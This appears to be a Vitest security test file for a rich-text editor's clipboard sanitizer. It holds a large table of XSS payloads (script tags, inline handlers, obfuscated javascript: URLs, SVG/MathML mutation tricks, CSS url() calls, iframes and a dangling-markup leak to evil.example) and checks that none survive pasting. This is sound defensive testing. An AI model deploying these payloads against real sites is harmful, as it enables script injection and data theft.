import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { makeInstance, destroyInstance, paste, copy, dom, html, text, findActiveContent, type Instance } from './helpers';
import { sanitizeHTML } from '../../src/editor/extensions/sanitizer';
/**
 * Section K: security and sanitization of pasted clipboard content, through the real paste event path
 * (handlePaste -> clipboardTextParser -> transformPastedHTML -> schema parse -> transaction).
 * Every payload is checked in three places: the editor's internal document (getJSON), the live DOM and getHTML().
 * No sanitizer rule is relaxed here; a failure in this file is a security finding.
 */
let b: Instance;
beforeEach(() => { b = makeInstance('<p>existing</p>'); b.editor.commands.focus('end'); });
afterEach(() => destroyInstance(b));
const DANGEROUS_VALUE = /^\s*(javascript|vbscript|data:text|data:image\/svg)/i;
/**
 * "rendered" checks the live DOM and the serialized HTML structurally (text that merely mentions "javascript:" is fine).
 * "full" additionally checks the internal document (getJSON) and the raw serialized string.
 */
function assertSafe(i: Instance, level: 'full' | 'rendered' = 'full') {
    expect(findActiveContent(i.editor, i.host)).toEqual([]);
    if (level === 'rendered') return;
    // Internal document representation: no attribute value may carry a script scheme or inline handler.
    const walk = (node: any) => {
        for (const [k, v] of Object.entries(node.attrs ?? {})) {
            if (typeof v !== 'string') continue;
            expect(DANGEROUS_VALUE.test(v.replace(/[\s\u0000-\u001f]/g, '')), `doc attr ${k}=${v}`).toBe(false);
            expect(/url\s*\(|expression\s*\(|@import/i.test(v), `doc attr ${k}=${v}`).toBe(false);
        }
        for (const m of node.marks ?? []) walk(m);
        for (const c of node.content ?? []) walk(c);
    };
    walk(i.editor.getJSON());
    const out = html(i.editor);
    expect(out).not.toMatch(/<script|<object|<embed|<svg|<math|<form|<style|<link|<meta|<base|\son\w+\s*=|srcdoc\s*=|javascript:|vbscript:/i);
    // Serialization is a fixpoint of the sanitizer: re-sanitizing the output changes nothing that matters.
    expect(sanitizeHTML(out)).not.toMatch(/<script|\son\w+\s*=|javascript:/i);
}
const PAYLOADS: Record<string, string> = {
    'script element': '<p>a</p><script>window.__pwned=1</script>',
    'script in body of a table': '<table><tbody><tr><td><script>window.__pwned=1</script>x</td></tr></tbody></table>',
    'onerror on img': '<img src="https://example.com/a.png" onerror="window.__pwned=1">',
    'onerror on broken img': '<img src=x onerror=window.__pwned=1>',
    'onclick on paragraph': '<p onclick="window.__pwned=1">x</p>',
    'onload on body/svg': '<body onload="window.__pwned=1"><svg onload="window.__pwned=1"></svg></body>',
    'onmouseover on link': '<a href="https://example.com" onmouseover="window.__pwned=1">x</a>',
    'onfocus autofocus': '<input autofocus onfocus="window.__pwned=1">',
    'javascript: link': '<a href="javascript:window.__pwned=1">x</a>',
    'javascript: with whitespace': '<a href=" \tjava\nscript:window.__pwned=1">x</a>',
    'javascript: entity encoded': '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;window.__pwned=1">x</a>',
    'javascript: hex entity no semicolon': '<a href="&#x6A&#x61vascript:window.__pwned=1">x</a>',
    'javascript: uppercase': '<A HREF="JAVASCRIPT:window.__pwned=1">x</A>',
    'javascript: in image': '<img src="javascript:window.__pwned=1">',
    'javascript: in link around image': '<a href="javascript:window.__pwned=1"><img src="https://example.com/i.png"></a>',
    'vbscript: link': '<a href="vbscript:msgbox(1)">x</a>',
    'data:text/html link': '<a href="data:text/html;base64,PHNjcmlwdD53aW5kb3cuX19wd25lZD0xPC9zY3JpcHQ+">x</a>',
    'data:image/svg+xml image': '<img src="data:image/svg+xml;utf8,<svg onload=window.__pwned=1 xmlns=http://www.w3.org/2000/svg></svg>">',
    'svg with script': '<svg><script>window.__pwned=1</script><a xlink:href="javascript:window.__pwned=1"><text>t</text></a></svg>',
    'svg animate/use/foreignObject': '<svg><animate onbegin="window.__pwned=1" attributeName="x"/><use href="data:image/svg+xml,x"/><foreignObject><iframe src="javascript:1"></iframe></foreignObject></svg>',
    'math + mglyph': '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=window.__pwned=1&gt;">',
    'arbitrary iframe': '<iframe src="https://evil.example/"></iframe>',
    'javascript: iframe': '<iframe src="javascript:window.__pwned=1"></iframe>',
    'srcdoc iframe': '<iframe srcdoc="<script>window.__pwned=1</script>"></iframe>',
    'allowed host iframe with sandbox escape': '<iframe src="https://www.youtube.com/embed/dQw4w9WgXcQ" sandbox="allow-scripts allow-top-navigation allow-same-origin" onload="window.__pwned=1" allow="camera;microphone"></iframe>',
    'iframe on lookalike host': '<iframe src="https://www.youtube.com.evil.example/embed/x"></iframe><iframe src="https://evil.example/https://www.youtube.com/embed/x"></iframe>',
    'object': '<object data="javascript:window.__pwned=1"></object><object data="https://evil.example/x.swf"></object>',
    'embed': '<embed src="https://evil.example/x.swf"><embed src="javascript:1">',
    'applet/frameset/frame': '<applet code="x"></applet><frameset><frame src="https://evil.example/"></frameset>',
    'form with formaction': '<form action="javascript:window.__pwned=1"><button formaction="javascript:window.__pwned=1">b</button></form>',
    'meta refresh': '<meta http-equiv="refresh" content="0;url=javascript:window.__pwned=1"><p>m</p>',
    'base href hijack': '<base href="https://evil.example/"><a href="x">rel</a>',
    'link stylesheet': '<link rel="stylesheet" href="https://evil.example/x.css"><p>l</p>',
    'style element @import': '<style>@import url(https://evil.example/x.css); body{background:url(https://evil.example/t.gif)}</style><p>s</p>',
    'css url() in style attr': '<p style="background:url(https://evil.example/t.gif)">x</p><span style="background-image:url(javascript:1)">y</span>',
    'css expression': '<p style="width:expression(window.__pwned=1)">x</p>',
    'css behavior/-moz-binding': '<p style="behavior:url(x.htc);-moz-binding:url(x.xml#y)">x</p>',
    'css overlay (position fixed full page)': '<p style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:99999">cover</p>',
    'css escape obfuscation': '<p style="background:\\75rl(https://evil.example/t.gif)">x</p><p style="color:red;/*c*/background:u/**/rl(https://e)">y</p>',
    'css import in style attr': '<p style="@import \'https://evil.example/x.css\'">x</p>',
    'html in comment': '<!--><script>window.__pwned=1</script>--><p>c</p><!--[if IE]><script>window.__pwned=1</script><![endif]-->',
    'script split across tags': '<scr<script>ipt>window.__pwned=1</scr</script>ipt>',
    'tag name case/null tricks': '<ScRiPt>window.__pwned=1</sCrIpT><scr\u0000ipt>window.__pwned=1</script>',
    'attribute without space': '<img/src=x/onerror=window.__pwned=1>',
    'backtick attribute': '<img src=`x` onerror=`window.__pwned=1`>',
    'namespace confusion': '<svg><p><style><img src=x onerror=window.__pwned=1></style></p></svg>',
    'noscript/template/textarea breakout': '<noscript><p title="</noscript><img src=x onerror=window.__pwned=1>"></noscript><template><img src=x onerror=window.__pwned=1></template><textarea></textarea><img src=x onerror=window.__pwned=1>',
    'nested in table': '<table><tbody><tr><td onclick="window.__pwned=1"><a href="javascript:1">x</a><img src=x onerror=1></td></tr></tbody></table>',
    'nested in link': '<a href="https://ok.example"><img src=x onerror=window.__pwned=1><svg onload=1></svg></a>',
    'nested in image wrapper': '<p><span><b><i><img src="javascript:1" onerror="window.__pwned=1" onload="window.__pwned=1"></i></b></span></p>',
    'nested in list': '<ul><li onclick="1"><a href="javascript:1">x</a></li></ul>',
    'dangerous link in heading': '<h1 onclick="1"><a href="javascript:1">h</a></h1>',
    'media tags': '<video src="javascript:1" onerror="window.__pwned=1" poster="javascript:1"></video><audio src="javascript:1" onerror="1"></audio><source src="javascript:1"><track src="javascript:1">',
    'ping/xlink/formaction attrs': '<a href="https://ok.example" ping="https://evil.example/p">x</a><a xlink:href="javascript:1">y</a>',
    'dangling markup': '<img src="https://evil.example/?q=<p>secret',
    'checkbox input': '<input type="checkbox" checked onclick="window.__pwned=1"><input type="image" src="javascript:1"><input type="text" value="x">',
};
describe('K. paste: attack payloads (text/html)', () => {
    it.each(Object.entries(PAYLOADS))('K01 %s', (_n, payload) => {
        expect(() => paste(b.editor, { 'text/html': payload, 'text/plain': 'fallback' })).not.toThrow();
        assertSafe(b);
        expect(text(b.editor)).toContain('existing');
    });
    it.each(Object.entries(PAYLOADS))('K02 %s (text/html only, caret in empty paragraph)', (_n, payload) => {
        const i = makeInstance('');
        paste(i.editor, { 'text/html': payload });
        assertSafe(i);
        destroyInstance(i);
    });
    it.each(Object.entries(PAYLOADS))('K03 %s pasted as a Word-style CF_HTML fragment', (_n, payload) => {
        paste(b.editor, { 'text/html': `<html><body><!--StartFragment-->${payload}<!--EndFragment--></body></html>` });
        assertSafe(b);
    });
    it.each(Object.entries(PAYLOADS))('K04 %s pasted over a selection', (_n, payload) => {
        b.editor.commands.selectAll();
        paste(b.editor, { 'text/html': payload });
        assertSafe(b);
    });
    it('K05 payload copied out of the editor and pasted again stays safe (round trip)', () => {
        paste(b.editor, { 'text/html': Object.values(PAYLOADS).join('') });
        b.editor.commands.selectAll();
        const clip = copy(b.editor);
        expect(clip.getData('text/html')).not.toMatch(/<script|\son\w+\s*=|javascript:/i);
        const other = makeInstance('');
        paste(other.editor, clip);
        assertSafe(other);
        destroyInstance(other);
    });
});
describe('K. paste: text/plain and Markdown channel', () => {
    it.each([
        '<script>window.__pwned=1</script>',
        '<img src=x onerror=window.__pwned=1>',
        '[x](javascript:window.__pwned=1)',
        '![i](javascript:window.__pwned=1)',
        '[x](  javascript:window.__pwned=1)',
        '[x](java&#115;cript:window.__pwned=1)',
        '[x](data:text/html;base64,PHNjcmlwdD4=)',
        '<a href="javascript:window.__pwned=1">x</a>',
        '<iframe src="javascript:1"></iframe>',
        '<svg onload=window.__pwned=1>',
        '[ref]\n\n[ref]: javascript:window.__pwned=1',
        '<https://evil.example>\n\n<javascript:window.__pwned=1>',
        '# <img src=x onerror=1>\n\n- <script>1</script>\n\n> <iframe src=javascript:1>',
    ])('K10 plain text %j never becomes active content (DOM and serialized HTML)', (payload) => {
        paste(b.editor, { 'text/plain': payload });
        assertSafe(b, 'rendered');
        for (const a of Array.from(dom(b.editor).querySelectorAll('a'))) expect(a.getAttribute('href') ?? '').not.toMatch(/^\s*(javascript|vbscript|data):/i);
    });
    // Regression for CP-SEC-01: the Markdown clipboard parser must not store unsafe hrefs in the internal document (getJSON).
    it.each([
        '[x](javascript:window.__pwned=1)',
        '[x](data:text/html;base64,PHNjcmlwdD4=)',
    ])('K13 Markdown link %j is rejected in the internal document too', (payload) => {
        paste(b.editor, { 'text/plain': payload });
        assertSafe(b, 'full');
    });
    it('K11 markup in text/plain is inserted as visible text, not parsed', () => {
        paste(b.editor, { 'text/plain': '<script>x</script><b>y</b>' });
        expect(dom(b.editor).querySelector('script, b')).toBeNull();
        expect(text(b.editor)).toContain('<script>x</script><b>y</b>');
    });
    it('K12 text/html wrapper that hides a payload in text/plain only: html path wins and is sanitized', () => {
        paste(b.editor, { 'text/html': '<pre>x</pre>', 'text/plain': '<img src=x onerror=window.__pwned=1>' });
        assertSafe(b);
    });
});
describe('K. execution canary', () => {
    // jsdom executes inline handlers/scripts of elements it inserts, so a missed payload sets window.__pwned.
    const realWindow = (): any => {
        const probe = document.createElement('iframe');
        document.body.appendChild(probe);
        const w = (probe.contentWindow as any).parent;
        probe.remove();
        return w;
    };
    beforeEach(() => { delete realWindow().__pwned; delete (window as any).__pwned; });
    it('K20 nothing executes after pasting every payload and clicking/hovering every link and image', async () => {
        paste(b.editor, { 'text/html': Object.values(PAYLOADS).join('') });
        for (const el of Array.from(b.host.querySelectorAll('a, img, p, td, input'))) {
            (el as HTMLElement).click?.();
            el.dispatchEvent(new MouseEvent('mouseover', { bubbles: true }));
            el.dispatchEvent(new Event('error'));
            el.dispatchEvent(new Event('load'));
            el.dispatchEvent(new Event('focus'));
        }
        await new Promise((r) => setTimeout(r, 80));
        expect(realWindow().__pwned).toBeUndefined();
        expect((window as any).__pwned).toBeUndefined();
    });
    it('K21 canary self-check: an unsanitized javascript: iframe DOES execute here, so a silent K20 pass is meaningful', async () => {
        const d = document.createElement('div');
        document.body.appendChild(d);
        d.innerHTML = '<iframe src="javascript:parent.__pwned=1"></iframe>';
        await new Promise((r) => setTimeout(r, 80));
        const fired = (window as any).__pwned === 1 || realWindow().__pwned === 1;
        d.remove();
        expect(fired).toBe(true);
    });
});describe('K. link and media attributes that remain are safe', () => {
    it('K30 external links never keep target=_blank without rel=noopener', () => {
        paste(b.editor, { 'text/html': '<a href="https://example.com" target="_blank" rel="opener">x</a><a href="https://example.org" target="_blank">y</a>' });
        for (const a of Array.from(dom(b.editor).querySelectorAll('a[target="_blank"]'))) expect(a.getAttribute('rel') ?? '').toMatch(/noopener/);
    });
    it('K31 allowed video embeds are rebuilt with the hardened sandbox, not the pasted attributes', () => {
        paste(b.editor, { 'text/html': '<iframe src="https://www.youtube.com/embed/dQw4w9WgXcQ" sandbox="allow-top-navigation allow-forms" allow="camera" width="9999"></iframe>' });
        const out = html(b.editor);
        expect(out).toMatch(/youtube-nocookie\.com\/embed\/dQw4w9WgXcQ/);
        expect(out).not.toMatch(/allow-top-navigation|allow-forms|camera/);
        assertSafe(b);
    });
    it('K32 a pasted <style>/<link> cannot restyle the host page', () => {
        paste(b.editor, { 'text/html': '<style>body{display:none}</style><link rel="stylesheet" href="https://evil.example/x.css"><p>x</p>' });
        expect(document.head.innerHTML + document.body.innerHTML).not.toMatch(/body\{display:none\}|evil\.example\/x\.css/);
    });
    it('K33 pasted ids/classes cannot clash with the host page (id is namespaced or dropped for non-headings)', () => {
        const host = document.createElement('div');
        host.id = 'app-root';
        document.body.appendChild(host);
        paste(b.editor, { 'text/html': '<p id="app-root" class="admin-only">x</p>' });
        expect(b.host.querySelector('p#app-root')).toBeNull();
        host.remove();
    });
});
